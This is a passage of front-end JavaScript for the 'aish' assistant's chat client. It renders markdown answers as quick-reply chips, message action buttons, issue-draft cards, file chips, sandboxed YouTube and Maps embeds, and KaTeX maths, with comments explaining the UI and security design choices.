    // Passed as a one-item group so the picture carries the FILE it came from:
    // a chart aish drew is as savable as a photo you sent it ([ATTACH-SAVE]).
    const name = alt || target.split("/").pop();
    link.onclick = () => openPreview(src, name, [{ src, name, file: target }], 0);
  }
  link.appendChild(
    markdownImg(alt, src, target, live, () => {
      link.textContent = `🖼 ${alt || target} (unavailable)`;
      link.classList.add("img-broken");
    })
  );
  return link;
}

// Quick replies (#17): [Label](aish-reply://answer text) links render as
// tap chips; tapping feeds the answer into the composer (like tapping an
// old prompt bubble) so the user can edit or just hit send — the sent text
// then shows as a normal user message. The scheme is intercepted here — it
// never navigates and needs no JSON output or schema support from the
// model, so small local models can use it too.
function quickReplyChip(label, payload) {
  const btn = document.createElement("button");
  btn.type = "button";
  btn.className = "quick-reply";
  // Trim stray whitespace/\r (#80): INLINE_RE's label group isn't whitespace-
  // aware, so a chip built from a source line with trailing \r (or the model
  // just leaving a space before "]") would otherwise carry it into the button.
  label = (label || "").trim();
  btn.textContent = label;
  let reply = (payload || "").trim();
  try { reply = decodeURIComponent(reply) || reply; } catch { /* keep raw */ }
  if (!reply) reply = label;
  // #116: a tapped chip submits immediately for a fast one-tap reply — UNLESS
  // its payload is meant to be completed by the user first (it ends with ':' or
  // trailing whitespace, e.g. the feedback "Edit" chip "…change the draft: "),
  // in which case it just seeds the composer and waits for you to finish typing.
  const seedOnly = /[\s:]$/.test(payload || "");
  btn.onclick = () => {
    if (input.value.trim() && input.value.trim() !== reply) {
      showToast("clear the input first to use a quick reply");
      return;
    }
    input.value = reply;
    input.setSelectionRange(reply.length, reply.length);
    resizeInput();
    if (seedOnly) {
      input.focus(); // let the user complete the sentence before sending
    } else {
      submitInput({ fromChip: true }); // one-tap send — as a message, never a command
    }
  };
  return btn;
}

// Chips are one-shot: once ANY user reply goes out — a fed chip or a typed
// answer — every chip still on screen disappears. Paragraphs that held
// nothing but chips collapse with them.
function retireQuickReplies() {
  for (const btn of messagesEl.querySelectorAll(".quick-reply:not(.spent)")) {
    btn.classList.add("spent");
    const p = btn.parentElement;
    const emptied = p?.tagName === "P" && [...p.childNodes].every((node) =>
      node.nodeType === Node.TEXT_NODE
        ? !node.textContent.trim()
        : node.classList?.contains("spent"));
    if (emptied) p.classList.add("spent");
  }
}

// [MESSAGE-ACTIONS-START]
// Message actions: buttons that belong to a LINE of a message and stay there.
// The industry's second mechanism beside one-shot suggested replies (Telegram
// inline keyboards, Slack Block Kit buttons, Adaptive Cards Action.Execute): a
// press goes to the server as the owner's own act — never into the chat as a
// message, so no model turn runs and nothing is retired — and the line is
// redrawn in place from the state the server answers with, with the inverse
// act beside it (undo instead of a confirmation).
//
// Who may make one: only code. `[label](aish-action://…)` renders as inert
// text wherever it appears; the buttons exist only once a turn's `done` says
// `presented` — the answer was composed by aish's code, no model wrote it —
// and only inside THAT answer. A model that writes the link gets its label as
// plain words. (A quick reply a model writes can still SEND words; that path
// keeps its own gates.)
//
// What a button shows is the item store's fact, never this screen's memory of
// a press: `item_states` answers ref → "done" | "open" | "gone", pushed to
// every device after a press and asked for again whenever a turn ends.
const itemStates = new Map(); // ref → "done" | "open" | "gone"
const itemPending = new Set(); // refs with a press on its way

function itemActionMark(label, verb, ref) {
  const mark = document.createElement("span");
  mark.className = "item-action-mark";
  mark.dataset.verb = verb;
  mark.dataset.ref = ref;
  mark.textContent = (label || "").trim();
  return mark;
}

function armItemActions(answer) {
  const refs = [];
  for (const mark of answer.querySelectorAll("span.item-action-mark")) {
    const btn = document.createElement("button");
    btn.type = "button";
    btn.className = "item-action";
    btn.dataset.verb = mark.dataset.verb;
    btn.dataset.ref = mark.dataset.ref;
    btn.dataset.label = mark.textContent;
    btn.textContent = mark.textContent;
    btn.onclick = () => pressItemAction(btn.dataset.verb, btn.dataset.ref);
    mark.replaceWith(btn);
    drawItemAction(btn);
    refs.push(btn.dataset.ref);
  }
  if (refs.length) send({ type: "item_states", refs: [...new Set(refs)] });
}

// One button, drawn from the store's state for its ref. A resolve button on
// a resolved item is no longer a button to press but the record of the act,
// with its inverse beside it.
function drawItemAction(btn) {
  const { verb, ref, label } = btn.dataset;
  const state = itemStates.get(ref);
  const pending = itemPending.has(ref);
  const acted = verb === "resolve" && state === "done";
  btn.classList.toggle("acted", acted);
  btn.classList.toggle("pending", pending);
  btn.disabled = pending || acted || state === "gone";
  btn.textContent = acted ? `✓ ${label}` : label;
  btn.title = state === "gone" ? "no longer among your inbox items" : "";
  const row = btn.closest("li");
  if (row) row.classList.toggle("item-acted", acted);
  let undo = btn.nextElementSibling;
  if (undo && !undo.classList.contains("item-action-undo")) undo = null;
  if (acted && !undo) {
    undo = document.createElement("button");
    undo.type = "button";
    undo.className = "item-action-undo";
    undo.textContent = "undo";
    undo.onclick = () => pressItemAction("restore", ref);
    btn.after(undo);
  } else if (!acted && undo) {
    undo.remove();
    undo = null;
  }
  if (undo) undo.disabled = pending;
}

function drawItemActions() {
  for (const btn of messagesEl.querySelectorAll("button.item-action")) drawItemAction(btn);
}

function armedItemRefs() {
  return [...new Set([...messagesEl.querySelectorAll("button.item-action")]
    .map((btn) => btn.dataset.ref))];
}

// Shown at once, as pressed; the server's answer is what stays. A press that
// never reaches the server, or is refused, puts the line back as it was.
function pressItemAction(verb, ref, confirmed) {
  if (itemPending.has(ref)) return;
  const before = itemStates.get(ref);
  const back = () => {
    itemPending.delete(ref);
    if (before === undefined) itemStates.delete(ref); else itemStates.set(ref, before);
    drawItemActions();
  };
  itemPending.add(ref);
  itemStates.set(ref, verb === "resolve" ? "done" : "open");
  drawItemActions();
  act({ type: "item_action", verb, ref, ...(confirmed ? { confirmed: true } : {}) },
      { label: verb === "resolve" ? "Marking it done" : "Undo", lost: back });
}

// A turn ended. Code composed this answer → its buttons are real. Any other
// live turn may have changed an item (the model's own tool), so ask again.
function settleItemActions(event, answered) {
  if (event.presented) {
    if (answered) armItemActions(answered);
    return;
  }
  if (replaying) return;
  const refs = armedItemRefs();
  if (refs.length) send({ type: "item_states", refs });
}

function onItemStates(event) {
  for (const [ref, state] of Object.entries(event.states || {})) {
    itemStates.set(ref, state);
    itemPending.delete(ref);
  }
  drawItemActions();
}

function onItemActionResult(event) {
  const { verb, ref } = event;
  if (event.confirm) {
    // The item carries a caution mark as of now: the server applied nothing
    // and hands back its own sentence for him to confirm.
    itemPending.delete(ref);
    itemStates.set(ref, "open");
    drawItemActions();
    askConfirm({
      title: "Mark as done?",
      body: `This item carries a caution mark. ${event.confirm}`,
      verb: "Mark as done",
      action: () => pressItemAction(verb, ref, true),
    });
    return;
  }
  itemPending.delete(ref);
  if (!event.ok) {
    // The state to draw came beside this answer (`item_states`); if it did
    // not, an optimistic "done" must not stay on a press that was refused.
    if (verb === "resolve" && itemStates.get(ref) === "done") itemStates.set(ref, "open");
    showToast(event.text || "that did not happen");
  }
  drawItemActions();
}
// [MESSAGE-ACTIONS-END]

// Issue-draft card (#110): a ```aish-issue block is the finished feedback issue
// — the ONE thing the user reviews and the EXACT text the backend files. Parse
// it (mirror of server.py parse_issue_block: line 1 `title:`, optional `---`
// separator, the rest is the body verbatim) and render a review card: bold
// title, the body as markdown, then Create / Edit controls. "Create the issue"
// sends {type:create_issue} — the backend files the stashed draft as the user's
// own action (no model, no approval gate, repo pinned). "Edit" is an ordinary
// quick reply that seeds the composer so the user tells the model what to change.
function issueDraftCard(inner) {
  const lines = inner.replace(/\r\n?/g, "\n").split("\n");
  const first = (lines[0] || "").trim();
  const title = /^title:/i.test(first) ? first.slice(first.indexOf(":") + 1).trim() : first;
  let rest = lines.slice(1);
  if (rest.length && rest[0].trim() === "---") rest = rest.slice(1); // optional separator
  const body = rest.join("\n").trim();

  const card = document.createElement("div");
  card.className = "issue-draft";
  const head = document.createElement("div");
  head.className = "issue-draft-title";
  head.textContent = title;
  card.appendChild(head);
  const bodyEl = document.createElement("div");
  bodyEl.className = "issue-draft-body md";
  bodyEl.appendChild(renderMarkdown(body));
  card.appendChild(bodyEl);

  const controls = document.createElement("div");
  controls.className = "issue-draft-controls";
  const createBtn = document.createElement("button");
  createBtn.type = "button";
  createBtn.className = "issue-draft-create";
  createBtn.textContent = "Create the issue";
  createBtn.onclick = () => {
    if (createBtn.disabled) return;
    if (act({ type: "create_issue" }, {
      label: "filing that issue",
      lost: () => controls.classList.remove("spent"), // it can fire again — it never fired
    })) {
      controls.classList.add("spent"); // one-shot: a filed draft can't refire
    }
  };
  controls.appendChild(createBtn);
  // Edit reuses the quick-reply chip so it behaves exactly like today's edit
  // chip — it seeds the composer, the user says what to change, the model
  // re-drafts a fresh aish-issue block.
  controls.appendChild(quickReplyChip("Edit", "I'd like to change the draft: "));
  card.appendChild(controls);
  return card;
}

// Rich embeds (#50): whitelisted YouTube / Google Maps links become inline
// cards in the WEB transcript only — the CLI keeps plain markdown links.
// Security: only strictly-matched ids/queries ever reach an iframe src, and
// the value is decoded then re-encoded with encodeURIComponent, so raw
// model/page text is never interpolated into a frame URL. Frames are
// sandboxed, given no referrer, and share no origin with aish.
const YOUTUBE_RE =
  /^https?:\/\/(?:www\.)?(?:youtube\.com\/(?:watch\?(?:[^#]*&)?v=|shorts\/)([a-zA-Z0-9_-]{11})|youtu\.be\/([a-zA-Z0-9_-]{11}))(?:[#&?/]|$)/;
// The path segment after /maps varies by link type (bare, /search/, /dir/,
// /place/…) — (?:\/[^?#\s]*)? absorbs any of it so the query string (the part
// that actually gets parsed below) is still reached.
const MAPS_RE =
  /^https?:\/\/(?:maps\.google\.com\/maps|(?:www\.)?google\.[a-z.]+\/maps)(?:\/[^?#\s]*)?\?([^#\s]+)/;

const YT_PLAY_SVG =
  '<svg viewBox="0 0 68 48" aria-hidden="true"><path class="yt-btn" d="M66.52 7.74a8 8 0 0 0-5.63-5.66C55.94 1 34 1 34 1S12.06 1 7.11 2.08A8 8 0 0 0 1.48 7.74 83.7 83.7 0 0 0 .5 24a83.7 83.7 0 0 0 .98 16.26 8 8 0 0 0 5.63 5.66C12.06 47 34 47 34 47s21.94 0 26.89-1.08a8 8 0 0 0 5.63-5.66A83.7 83.7 0 0 0 67.5 24a83.7 83.7 0 0 0-.98-16.26z"/><path class="yt-arrow" d="M27 34l18-10-18-10z"/></svg>';

// [ONE-CARD-START]
// One card per video per answer. A turn about a video routinely produces the
// still AND a link to it — `show_image` on the thumbnail, then "here is a
// summary of [the video](…)" in the prose — and each of those used to become
// its own card, so the answer opened with the same picture twice, once with a
// play button on it (the state of the transcript in issue #217).
//
// The FIRST occurrence wins and every later one degrades to a plain hyperlink,
// so a duplicate costs a link and never a second copy of the picture. Order is
// the model's: the composed poster line (`_show_image` hands one back for a
// video thumbnail) normally leads the answer, which is why it is the one that
// becomes the card.
//
// The scope is the ANSWER, not the render call, and the two are different while
// a turn streams: `renderAnswerNow` re-renders the live tail on every token and
// freezes a growing prefix, so the set is owned by the caller — the prefix
// commits into it, the tail is handed a throwaway copy (`renderMarkdown`).
let cardScope = null;

// Claim `id` for a card, or refuse because this answer already has one.
// Unscoped renders (a tool result, an issue draft) claim freely: there is no
// answer to be a duplicate within.
function claimVideoCard(id) {
  if (!cardScope) return true;
  if (cardScope.has(id)) return false;
  cardScope.add(id);
  return true;
}

// Is this link a video THIS answer already shows a card for? Read after a
// refused embed, to choose a fallback that is not another copy of the picture.
function videoAlreadyCarded(url) {
  const yt = cardScope ? url.match(YOUTUBE_RE) : null;
  return !!yt && cardScope.has(yt[1] || yt[2]);
}
// [ONE-CARD-END]

// Returns an embed element for a whitelisted link, or null so the caller
// falls back to a normal <a>. `label` is used as accessible text/alt.
// `poster` (optional, from the [![img](src)](url) form) is a resolved image src
// shown INSTEAD of loading the frame immediately — see mapsCard.
function embedForLink(label, url, poster) {
  const yt = url.match(YOUTUBE_RE);
  if (yt) {
    const id = yt[1] || yt[2];
    return claimVideoCard(id) ? youtubeEmbed(id, label, poster) : null;
  }
  const maps = url.match(MAPS_RE);
  if (maps) {
    const params = new URLSearchParams(maps[1]);
    const saddr = params.get("saddr");
    const daddr = params.get("daddr");
    if (saddr && daddr) {
      return mapsDirectionsEmbed(saddr, daddr, label, poster);
    }
    // "q" is the classic ?q= link param; "query" is what the standard
    // /maps/search/?api=1&query=... share links use instead.
    const q = params.get("q") || params.get("query");
    if (q) {
      return mapsEmbed(encodeURIComponent(q), label, poster);
    }
    // No renderable query (e.g. only @lat,lng / view params) — plain link.
    return null;
  }
  return null;
}

// [FILE-LINK-START]
// A link to a file ON THIS MACHINE is not a link — it is the file, and it draws
// the way every other file in the transcript draws (#237).
//
// The gap this closes: aish drives the owner's signed-in portal, clicks
// "Pobierz e-fakturę", and the invoice lands in its downloads folder. The model
// could then say where it was and read it aloud, and that was all — the owner
// had a path in a sentence and no way to touch the document aish had just
// fetched for him. `/download` would have served it the whole time; nothing in
// an ANSWER could ask.
//
// It goes through `embedForLink` because that is already the seam for "this
// link is really something else": a YouTube URL becomes a player, a Maps URL
// becomes a map, and an absolute local path becomes the file. And it hands off
// to `attachmentChip`, so there is ONE answer to what a file looks like and
// what tapping it does — a PDF opens onto its pages, anything else saves.
//
// A file EXTENSION is required, so a site-relative link the model wrote by hand
// (`[the docs](/help)`) stays an anchor rather than becoming a chip for a file
// that does not exist. Both were broken before; only one of them is a file.
const LOCAL_FILE_RE = /^\/[^\n]*\.[A-Za-z0-9]{1,8}$/;

function fileChip(label, url) {
  if (!LOCAL_FILE_RE.test(url)) return null;
  const name = url.split("/").pop() || url;
  // An image is a picture, not a chip — the same call `attachmentNode` makes.
  // Written as an ordinary link by a model that had a path and no picture, it
  // still shows the picture.
  if (ATTACH_IMAGE_RE.test(name) && imageSrc(url)) return inlineImage(label || name, url);
  const chip = attachmentChip({ kind: kindOfFile(name), name, path: url });
  chip.classList.add("md-file-chip");
  return chip;
}
// [FILE-LINK-END]

// [CONTROL-CHIP-START]
// A control on the browsed page, shown in place (#364). It is the MODEL's to
// press, not the owner's, so this is a read-only marker — no href, no click —
// that just shows the reading which words are a control, the way a real page
// styles its buttons and links. The reference and its nonce are machinery and
// never shown.
function controlChip(label) {
  const chip = document.createElement("span");
  chip.className = "ctrl-chip";
  chip.textContent = label;
  return chip;
}
// [CONTROL-CHIP-END]

// How long the player gets before the card admits nothing is happening.
//
// This is the WEAK net, and knowing why matters: a cross-origin frame cannot be
// asked whether it worked, and `load` is not the answer either — measured in
// Chrome, an iframe pointed at a blocked or unreachable host fires `load`
// exactly as a working one does, having painted its own error page. So this
// catches only true silence (a request left hanging), never the black box. What
// catches that is `cannotReachYouTube` below: the app's OWN offline authority,
// a fact aish already holds, instead of an interrogation the frame cannot
// answer. Generous on purpose — being early yanks a player that was merely slow.
const EMBED_FRAME_SLOW_MS = 8000;

// A player cannot possibly load when our own server is unreachable over the
// same radio (`offlineMode` is the socket's verdict, not navigator.onLine's —
// see the connectivity block). navigator.onLine only ever ACCELERATES the
// conclusion, which is the same weighting the rest of the file gives it.
function cannotReachYouTube() {
  return offlineMode || (typeof navigator !== "undefined" && navigator.onLine === false);
}

// [EMBED-HANDOFF-START]
// What a tap on an embed card LOOKS like while the frame is on its way.
//
// The tap swapped our badge for a third-party frame that takes a moment to
// paint, and in that moment the card said nothing — the picture either sat
// there unchanged (video) or was replaced by an empty box (maps, which threw
// its poster away). Reported from the phone as "I have to click twice", and
// for the video that is literally true: the player arrives PAUSED on iOS
// whatever `autoplay=1` asks for, because the gesture does not cross into a
// newly created cross-origin frame, so the real play button is YouTube's own
// and it is the second tap. A first tap with no legible result reads as a tap
// that never registered, which is the same law the pending-send bubble is
// built on (L6/L7): the change under the thumb has to be visible, and the
// screen must say what it is waiting for.
//
// So: our badge goes away AT ONCE, a spinner with words takes its place over
// the still, and it clears when the frame loads — leaving the player's own
// controls as the only thing to press. It does not pretend to be playback.
// How long the acknowledgement stays up at minimum. Measured in Chrome on a
// good connection: the frame's `load` lands ~300–450 ms after the tap, so
// clearing strictly on load can flash the spinner for a third of a second —
// long enough to be a flicker, too short to be read as "your tap registered",
// which is the one job it has. Held for at least this long instead.
const EMBED_HANDOFF_MIN_MS = 400;

function embedLoadingOverlay(text) {
  const overlay = document.createElement("div");
  overlay.className = "embed-loading";
  const ring = document.createElement("div");
  ring.className = "spin";
  const label = document.createElement("span");
  label.textContent = text;
  overlay.appendChild(ring);
  overlay.appendChild(label);
  return overlay;
}

// Take the acknowledgement down, honouring the floor above. `shown` is when it
// went up; a load inside the window defers the removal rather than cancelling
// it, so the sequence is always tap → visible wait → player, never a blink.
function clearEmbedLoading(overlay, shown) {
  if (!overlay) return;
  const left = EMBED_HANDOFF_MIN_MS - (embedNow() - shown);
  if (left <= 0) {
    overlay.remove();
    return;
  }
  setTimeout(() => overlay.remove(), left);
}

// Date.now() via a seam: the choreography checks run these functions in a vm
// with timers as data, and a real clock there makes the floor untestable.
function embedNow() {
  return Date.now();
}
// [EMBED-HANDOFF-END]

// `poster` (optional) is an already-resolved image src for this video's still,
// normally the local copy `show_image` stored. It BEATS YouTube's own thumbnail
// because it is same-origin, already fetched, and inside the offline mirror —
// `i.ytimg.com` is in none of those, so a chat read on a plane showed a black
// card where the picture had been.
function youtubeEmbed(id, label, poster) {
  const watchUrl = `https://www.youtube.com/watch?v=${id}`;
  const card = document.createElement("div");
  card.className = "embed embed-youtube";
  card.setAttribute("role", "button");
  card.tabIndex = 0;
  card.setAttribute("aria-label", `Play video: ${label}`);

  const img = document.createElement("img");
  img.className = "embed-thumb";
  img.loading = "lazy";
  img.alt = label;
  img.src = poster || `https://img.youtube.com/vi/${id}/hqdefault.jpg`;
  card.appendChild(img);

  const play = document.createElement("div");
  play.className = "embed-play";
  play.innerHTML = YT_PLAY_SVG;
  card.appendChild(play);

  let frame = null;
  let watchdog = 0;
  let stalled = null;
  let loading = null;
  let shown = 0;

  // The still is NOT thrown away when the player opens (it used to be — the
  // frame replaced every child), so there is something behind the frame when
  // the frame turns out to be nothing. CSS lays the active frame over it.
  const activate = () => {
    if (frame) return; // already playing; a second tap must not restack it
    if (stalled) { stalled.remove(); stalled = null; }
    // Don't open a frame that cannot load: an iframe over the still paints its
    // own blank error page, which is the black box — and it fires `load`, so
    // nothing downstream would ever notice. Say it instead, and keep the still.
    if (cannotReachYouTube()) {
      stall("Offline");
      return;
    }
    frame = document.createElement("iframe");
    frame.className = "embed-frame";
    // playsinline is for iOS, where a play WITHOUT it hands the video to the
    // native fullscreen player — leaving the chat entirely for a tap that was
    // meant to start a video in place. autoplay is still asked for (desktop
    // honours it, which is where one tap really is one tap) but never relied
    // on: see [EMBED-HANDOFF] for why the second tap exists on the phone.
    frame.src = `https://www.youtube-nocookie.com/embed/${id}?autoplay=1&playsinline=1`;
    frame.title = label;
    frame.allow = "autoplay; encrypted-media; picture-in-picture; fullscreen";
    frame.allowFullscreen = true;
    // Origin only, never the path: YouTube authorizes embedding by referrer,
    // so no-referrer trips "error 153". strict-origin sends just the scheme+
    // host (e.g. https://aish.example) — enough to authorize, while the aish
    // path/session in the URL is withheld.
    frame.referrerPolicy = "strict-origin-when-cross-origin";
    // The player only bootstraps with allow-same-origin (it reads its own
    // youtube-nocookie.com storage). That is safe here BECAUSE the frame is
    // cross-origin to aish: allow-same-origin grants it YouTube's origin, not
    // aish's, so it still can't touch aish's DOM/cookies. The "allow-scripts +
    // allow-same-origin lets a frame drop its own sandbox" escape only matters
    // when the framed content is same-origin AS THE PARENT — it isn't here.
    frame.setAttribute("sandbox", "allow-scripts allow-same-origin allow-presentation");
    frame.addEventListener("load", () => {
      clearTimeout(watchdog);
      watchdog = 0;
      // The player is here: our overlay goes, so the only control on the card
      // is YouTube's own and there are never two play buttons to choose from.
      clearEmbedLoading(loading, shown);
      loading = null;
    });
    watchdog = setTimeout(() => stall(), EMBED_FRAME_SLOW_MS);
    play.remove();
    loading = embedLoadingOverlay("Loading player…");
    shown = embedNow();
    card.appendChild(loading);
    card.appendChild(frame);
    card.classList.add("embed-active");
    card.removeAttribute("role");
    card.removeAttribute("tabindex");
  };

  // The player is not going to happen: L7 — a screen that cannot show the truth
  // says so. Back to the still (which is why it was kept), with the one thing
  // that still works from here, and tappable again because the next attempt may
  // succeed — the connection this failed on is usually the thing that changes.
  const stall = (reason) => {
    watchdog = 0;
    if (frame) { frame.remove(); frame = null; }
    if (loading) { loading.remove(); loading = null; }
    card.classList.remove("embed-active");
    card.appendChild(play);
    card.setAttribute("role", "button");
    card.tabIndex = 0;
    stalled = document.createElement("div");
    stalled.className = "embed-stalled";
    const note = document.createElement("span");
    note.textContent = reason || "Couldn’t play here";
    const out = externalAnchor(watchUrl);
    out.textContent = "Open on YouTube";
    // Or the tap bubbles to the card and re-arms the player under the new tab.
    out.addEventListener("click", (e) => e.stopPropagation());
    stalled.appendChild(note);
    stalled.appendChild(out);
    card.appendChild(stalled);
  };

  card.addEventListener("click", activate);
  card.addEventListener("keydown", (e) => {
    if (e.key === "Enter" || e.key === " ") {
      e.preventDefault();
      activate();
    }
  });
  return card;
}

const MAP_OPEN_SVG =
  '<svg viewBox="0 0 24 24" aria-hidden="true"><path d="M12 2a7 7 0 0 0-7 7c0 5 7 13 7 13s7-8 7-13a7 7 0 0 0-7-7z" fill="currentColor"/><circle cx="12" cy="9" r="2.6" fill="var(--bg-elev2)"/></svg>';

// One map card, with or without a poster.
//
// WITHOUT a poster the frame loads immediately (the pre-existing behaviour for
// a bare maps link). WITH one — the [![static map](…)](maps link) form — the
// picture the tool already produced is painted instead, and the live frame is
// built on tap. That is not only cosmetic: the poster is same-origin and
// already stored, so it is what remains visible when the frame cannot load at
// all (offline, or Google blocked), where an eager iframe leaves a black box.
// Same interaction as the YouTube card above.
function mapsCard(frameSrc, label, poster) {
  const card = document.createElement("div");
  card.className = "embed embed-maps";
  const buildFrame = () => {
    const frame = document.createElement("iframe");
    frame.className = "embed-frame";
    frame.src = frameSrc;
    frame.title = label;
    frame.loading = "lazy";
    frame.referrerPolicy = "no-referrer";
    frame.allowFullscreen = true;
    // Same sandbox level as the YouTube embed above: allow-same-origin is safe
    // here BECAUSE maps.google.com is cross-origin to aish, so it grants Maps
    // its own origin (needed to bootstrap its "View larger map"/Directions UI)
    // without any ability to reach aish's origin. allow-popups-to-escape-sandbox
    // keeps the tab those buttons open from inheriting this sandbox; allow-forms
    // lets Maps' own search/route boxes submit.
    frame.setAttribute(
      "sandbox",
      "allow-scripts allow-same-origin allow-popups allow-popups-to-escape-sandbox allow-forms"
    );
    return frame;
  };

  if (!poster) {
    card.appendChild(buildFrame());
    return card;
  }

  card.classList.add("embed-poster");
  card.setAttribute("role", "button");
  card.tabIndex = 0;
  card.setAttribute("aria-label", `Open the interactive map: ${label}`);
  const img = document.createElement("img");
  img.className = "embed-thumb";
  img.loading = "lazy";
  img.alt = label;
  img.src = poster;
  card.appendChild(img);
  const badge = document.createElement("div");
  badge.className = "embed-play embed-open";
  badge.innerHTML = MAP_OPEN_SVG;
  card.appendChild(badge);

  let frame = null;
  let loading = null;
  let shown = 0;

  const activate = () => {
    if (frame) return; // the live map is already up
    // The poster STAYS, exactly as the video card's still does: replacing every
    // child meant the tap made the picture vanish and left an empty box for as
    // long as Google took to answer — which is the other half of "I have to
    // click twice" (a map that looks the same once loaded gives a tap no
    // legible result at all). The frame lands over it; see [EMBED-HANDOFF].
    frame = buildFrame();
    frame.addEventListener("load", () => {
      clearEmbedLoading(loading, shown);
      loading = null;
    });
    badge.remove();
    loading = embedLoadingOverlay("Opening live map…");
    shown = embedNow();
    card.appendChild(loading);
    card.appendChild(frame);
    card.classList.add("embed-active");
    card.classList.remove("embed-poster");
    card.removeAttribute("role");
    card.removeAttribute("tabindex");
    card.removeAttribute("aria-label");
  };
  card.addEventListener("click", activate);
  card.addEventListener("keydown", (e) => {
    if (e.key === "Enter" || e.key === " ") {
      e.preventDefault();
      activate();
    }
  });
  return card;
}

function mapsEmbed(query, label, poster) {
  return mapsCard(`https://maps.google.com/maps?q=${query}&output=embed`, label, poster);
}

function mapsDirectionsEmbed(saddr, daddr, label, poster) {
  const src =
    `https://maps.google.com/maps?saddr=${encodeURIComponent(saddr)}` +
    `&daddr=${encodeURIComponent(daddr)}&output=embed`;
  return mapsCard(src, label, poster);
}

// [![alt](image)](url) — an image that is ALSO a link. Deliberately kept out of
// INLINE_RE: its plain-link branch would read a remote-hosted poster as a link
// labelled "![alt", and adding a branch there would renumber ten capture groups
// the whole renderer indexes by hand. inlineMd tries this first at each
// position instead.
const IMAGE_LINK_RE = /\[!\[([^\]\n]*)\]\(([^)\s]+)\)\]\((https?:\/\/[^)\s]+)\)/;

// An embeddable target becomes a poster-backed card; anything else stays a
// perfectly ordinary clickable picture.
function imageLink(alt, imageTarget, url) {
  const poster = imageSrc(imageTarget);
  if (poster !== null) {
    const embed = embedForLink(alt, url, poster);
    if (embed) return embed;
  }
  const link = externalAnchor(url);
  link.className = "img-link";
  // Refused because this answer already cards that video ([ONE-CARD]): the
  // picture is on screen inside that card, so painting it again here is the
  // duplicate being avoided. The words become a plain link to the same video.
  if (videoAlreadyCarded(url)) {
    link.textContent = alt || url;
    return link;
  }
  if (poster === null) {
    link.textContent = alt || url;
    return link;
  }
  const live = !replaying && !offlineViewing;
  link.appendChild(
    markdownImg(alt, poster, imageTarget, live, () => {
      link.textContent = `🖼 ${alt || url} (unavailable)`;
      link.classList.add("img-broken");
    })
  );
  return link;
}

// [MATH-START]
// Mathematical notation (#391): the LaTeX a model writes renders as maths,
// through the vendored KaTeX. Kept OUT of INLINE_RE like IMAGE_LINK_RE, for
// the same reason (its group numbers are indexed by hand); findMath is tried
// beside the other two at each position and the earliest start wins.
//
// The unambiguous delimiters — $$…$$, \[…\] (display), \(…\) (inline) — are
// taken as they come. A single `$` is the ambiguous one: `it costs $5 and the
// other is $10` is prose, and a Gemini answer writes `$h$` and `$30\text{
// meters}$` a hundred times. KaTeX's own auto-render leaves `$` OFF for this
// reason; this is the conservative reading that keeps both, checked against
// both corpora in test_math_render.js. A `$…$` span is maths only when:
//   - the opening `$` is not preceded by a letter, digit or `$` (`US$5`), and
//     is followed by neither whitespace nor `$`;
//   - the span stays on one line and holds no `$`;
//   - the closing `$` is preceded by a non-space and followed by neither a
//     letter nor a digit (`$5-$10`, `$HOME/$PATH`);
//   - a span that STARTS with a digit must carry a LaTeX marker (\ ^ _ {):
//     `$30\text{ meters}$` is maths, `$5 for A$ and` is not.
// The unambiguous forms are not unambiguous in prose either: `$$` is the
// shell's PID and a price guide's rating ("critics rate it $$$"), `\(…\)` an
// escaped parenthesis. So a $$…$$, \[…\] or \(…\) span is maths only if it
// carries a LaTeX marker (\ ^ _ {) — every display span in the real answer
// does, prose never does. The single-`$` form keeps its own guards instead:
// `$h$`, `$B$`, `$TB = h$` are real inline maths with no marker (eight of
// the answer's 38). No form may hold a backtick: a code span inside would be
// swallowed (`$a `b$ c` d`), and the PDF's markdown stashes code spans
// before maths runs, so this is the rule that keeps the two surfaces equal.
// Anything refused stays literal text, byte for byte.
//
// Rendering is lossless by construction: a span KaTeX cannot parse is put back
// as its exact source (delimiters included), with KaTeX's message on `title`,
// so a bad expression looks like it does today and never becomes a half-parse
// that drops text. The source is model output, so nothing in it may act:
// KaTeX's `trust` is a function that THROWS for every command that would mint
// a link, an image or HTML attributes (\href, \url, \includegraphics, \html*),
// which routes those spans to the same verbatim fallback. `trust: false`
// alone was measured to render `\href` as a red word with its arguments
// dropped — inert, but a loss of text. maxSize bounds a hostile \rule and
// maxExpand a runaway \def.
// A display span may run over line breaks (the model often puts `$$` on its
// own lines) but never over a blank line: the block parser splits paragraphs
// there, exactly as stableBoundary splits a streaming answer, so hot and cold
// renders agree without this regex knowing about either.
const MATH_RE = new RegExp(
  "\\$\\$([\\s\\S]+?)\\$\\$" +
  "|\\\\\\[([\\s\\S]+?)\\\\\\]" +
  "|\\\\\\(([\\s\\S]+?)\\\\\\)" +
  "|\\$(?![\\s$])([^$\\n]*?[^$\\s\\\\])\\$(?![\\p{L}\\p{N}])",
  "gu"
);
const MATH_WORD_RE = /[\p{L}\p{N}$]/u;
const MATH_MARKER_RE = /[\\^_{]/;
const KATEX_OPTIONS = {
  throwOnError: true, // a failed parse is OURS to render verbatim
  trust: (context) => {
    throw new Error(`KaTeX: ${context.command} is not rendered from an answer`);
  },
  strict: "ignore",
  maxSize: 10,
  maxExpand: 1000,
};

// The earliest maths span in `text`, or null: {index, length, tex, display}.
function findMath(text) {
  let from = 0;
  while (from < text.length) {
    MATH_RE.lastIndex = from;
    const m = MATH_RE.exec(text);
    if (!m) return null;
    if (m[4] !== undefined) {
      const before = m.index > 0 ? text[m.index - 1] : "";
      const startsWithDigit = /^\d/.test(m[4]);
      if (MATH_WORD_RE.test(before) || (startsWithDigit && !MATH_MARKER_RE.test(m[4]))) {
        from = m.index + 1;
        continue;
      }
    }
    const tex = m[1] !== undefined ? m[1] : m[2] !== undefined ? m[2] : m[3] !== undefined ? m[3] : m[4];
    if (!tex.trim()) { from = m.index + 1; continue; }
    if (tex.includes("`")) { from = m.index + 1; continue; }
    if (m[4] === undefined && !MATH_MARKER_RE.test(tex)) { from = m.index + 1; continue; }
    return { index: m.index, length: m[0].length, tex, display: m[1] !== undefined || m[2] !== undefined };
  }
  return null;
}

function mathNode(source, tex, display) {
  const span = document.createElement("span");
  if (!window.katex) { // vendor script missing/blocked — the source, as before
    span.className = "math-source";
    span.textContent = source;
    return span;
  }
  try {
    katex.render(tex, span, { ...KATEX_OPTIONS, displayMode: display });
    span.className = display ? "math math-display" : "math";
  } catch (err) {
    span.className = "math-source";
    span.title = String((err && err.message) || err);
    span.textContent = source;
  }
  return span;
}
// [MATH-END]

function inlineMd(text) {
  const frag = document.createDocumentFragment();
  // [no-chips] (#46) is the model's opt-out from the quick-reply safety net —
